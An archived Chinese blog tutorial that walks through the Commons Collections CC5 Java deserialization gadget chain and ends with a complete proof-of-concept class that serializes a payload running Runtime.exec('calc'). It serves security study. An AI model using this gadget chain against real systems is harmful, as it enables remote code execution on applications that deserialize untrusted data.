---
title: cc5
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cc5
published_at: '2026-01-09'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- emo
summary: CC5 1 2 3 CC5的话其实就是在CC1的入口类上做了一点改动，从CC1中利用AnnotationInvocationHandler#readObject()换成利用BadAttributeValueExpException#readObject()
  后半段也是沿用了CC1的LazyMap#get()后半段 那就...
license: 版权归原作者所有
content_hash: sha256:4f6e96da637b83c21b52145446a2762ee88272490a507d931ad1a29daa5bd752
---

> **原文标题**：cc5
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cc5>
> **发布日期**：2026-01-09 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# CC5

```java
CC5的话其实就是在CC1的入口类上做了一点改动，从CC1中利用AnnotationInvocationHandler#readObject()换成利用BadAttributeValueExpException#readObject()

后半段也是沿用了CC1的LazyMap#get()后半段
```

![image-20260109141317062](./images/01.webp)

那就看看谁调用了get方法

### TiedMapEntry#getValue()

发现TiedMapEntry类中的getValue方法调用了get方法

![image-20260109142711488](./images/02.webp)

### TiedMapEntry#toString()

然后TiedMapEntry类的toString方法又调用了getValue方法

![image-20260109142828151](./images/03.webp)

### BadAttributeValueExpException#readObject

发现在BadAttributeValueExpException的readObject方法调用了toString方法

```
 private void readObject(ObjectInputStream ois) throws IOException, ClassNotFoundException {
        ObjectInputStream.GetField gf = ois.readFields();
        Object valObj = gf.get("val", null);

        if (valObj == null) {
            val = null;
        } else if (valObj instanceof String) {
            val= valObj;
        } else if (System.getSecurityManager() == null
                || valObj instanceof Long
                || valObj instanceof Integer
                || valObj instanceof Float
                || valObj instanceof Double
                || valObj instanceof Byte
                || valObj instanceof Short
                || valObj instanceof Boolean) {
            val = valObj.toString();
        } else { // the serialized object is from a version without JDK-8019292 fix
            val = System.identityHashCode(valObj) + "@" + valObj.getClass().getName();
        }
    }
```

![image-20260109143907934](./images/04.webp)

先看看看看这里的valObj参数是否可控s

```java
        ObjectInputStream.GetField gf = ois.readFields();
        Object valObj = gf.get("val", null);
```

先调用readFields从流中读取了所有的持久化字段，然后调用get()方法得到了名字是val的字段。

```
private Object val;
```

所以我们只要val变量可控那valObj就是可控的

```gdscript3
public class BadAttributeValueExpException extends Exception
public class Exception extends Throwable
public class Throwable implements Serializable
```

根据这里的继承关系可以发现是接入了序列化接口的

看一下构造方法

```java
 public BadAttributeValueExpException (Object val) {
        this.val = val == null ? null : val.toString();
    }
```

发现这里也会调用toString()方法，所以这里也会触发，那可能会导致反序列化的时候不会触发，那我们用之前的方法，先在给BadAttributeValueExpException传参数的时候不传入tiedMapEntry对象，然后反射修改val的值为tiedMapEntry就行。

```
package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class Main {
    public static void main(String[] args) throws Exception {

        Transformer[] TransformerArray = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getDeclaredMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(TransformerArray);

// 通过decorate()方法获取到LazyMap对象，并将ChainedTransformer传入
        LazyMap lazyMap = (LazyMap) LazyMap.decorate(new HashMap(), chainedTransformer);
        TiedMapEntry tiedMapEntry=new TiedMapEntry(lazyMap,"aaa");
        BadAttributeValueExpException badAttributeValueExpException=new BadAttributeValueExpException(null);

        Class a=Class.forName("javax.management.BadAttributeValueExpException");
        Field valfield = a.getDeclaredField("val");
        valfield.setAccessible(true);
        valfield.set(badAttributeValueExpException,tiedMapEntry);

        serialize(badAttributeValueExpException);
        unserialize("serialize");
    }
    public static void serialize(Object obj) throws Exception {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }
    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }
}
```

[JAVA反序列化——CC5链 - Infernity’s Blog](https://infernity.top/2024/04/18/JAVA%e5%8f%8d%e5%ba%8f%e5%88%97%e5%8c%96-CC5%e9%93%be/)

[(*´∇｀*)你回来啦~](https://wanth3f1ag.top/2025/06/28/Java%e5%8f%8d%e5%ba%8f%e5%88%97%e5%8c%96CC5%e9%93%be/)
